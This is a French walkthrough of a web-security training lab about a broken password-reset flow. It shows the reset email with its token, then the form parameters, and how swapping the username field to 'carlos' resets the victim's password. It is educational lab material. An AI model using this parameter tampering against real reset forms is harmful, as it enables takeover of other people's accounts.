---
icon: key
---

# Logique défaillante dans la réinitialisation de mot de passe

### Password reset broken logic

Le laboratoire présente une vulnérabilité dans le mécanisme de réinitialisation de mot de passe. L’objectif consiste à réinitialiser le mot de passe de **Carlos**, puis à accéder à sa page _My account_.\
Identifiants fournis :

* **wiener:peter**
* Nom d’utilisateur de la victime : **carlos**

### Analyse et étapes

#### 1. Fonction « Mot de passe oublié »

L’application propose une fonctionnalité de récupération via _Forgot password_.

<figure><img src="../../.gitbook/assets/{59329F4F-68B6-406A-80DC-7512DC57895F}.png" alt="" width="436"><figcaption></figcaption></figure>

Depuis cette section, il est possible de modifier l’adresse email associée au compte

<figure><img src="../../.gitbook/assets/{B0134D2A-71C9-4B46-A02F-ECE8D8E30759}.png" alt="" width="563"><figcaption></figcaption></figure>

#### 2. Réception du mail de réinitialisation

<figure><img src="../../.gitbook/assets/{94555F78-AEF9-48D4-908D-2A9C3A417138}.png" alt=""><figcaption></figcaption></figure>

Une fois l’email changé, un message contenant un lien de réinitialisation est envoyé.\
Le mail inclut un **token temporaire** dans l’URL :

```http
Sent:     2025-12-09 19:42:17 +0000
From:     "No reply" <no-reply@0ae200710383c04f868b0866005e0000.web-security-academy.net>
To:       wiener@exploit-0a46000003d9c0a086ee072901710023.exploit-server.net
Subject:  Account recovery

Hello!

Please follow the link below to reset your password.

https://0ae200710383c04f868b0866005e0000.web-security-academy.net/forgot-password?temp-forgot-password-token=nec3070jgtmwcvnxt5b0ipmdh9746umj

Thanks,
Support team
```

#### 3. Soumission du formulaire

En accédant à ce lien, l’application demande d’entrer un nouveau mot de passe.\
Les paramètres envoyés sont semblables à :

```bash
temp-forgot-password-token=nec3070jgtmwcvnxt5b0ipmdh9746umj
username=wiener
new-password-1=test
new-password-2=test
```

<figure><img src="../../.gitbook/assets/{77097069-21AA-454D-BBB7-62E13FB4B5EA}.png" alt=""><figcaption></figcaption></figure>

#### 4. Exploitation de la logique défectueuse

Le serveur ne vérifie **pas** que le token correspond réellement à l’utilisateur mentionné dans la requête.\
Il suffit de remplacer le champ **username=wiener** par **username=carlos** :

```bash
temp-forgot-password-token=nec3070jgtmwcvnxt5b0ipmdh9746umj
username=carlos
new-password-1=test
new-password-2=test
```

L’application accepte la demande, ce qui permet de définir un nouveau mot de passe pour Carlos.

<figure><img src="../../.gitbook/assets/{A10F3C95-2F8F-43BA-8B5C-BD7F82CF70C8}.png" alt=""><figcaption></figcaption></figure>
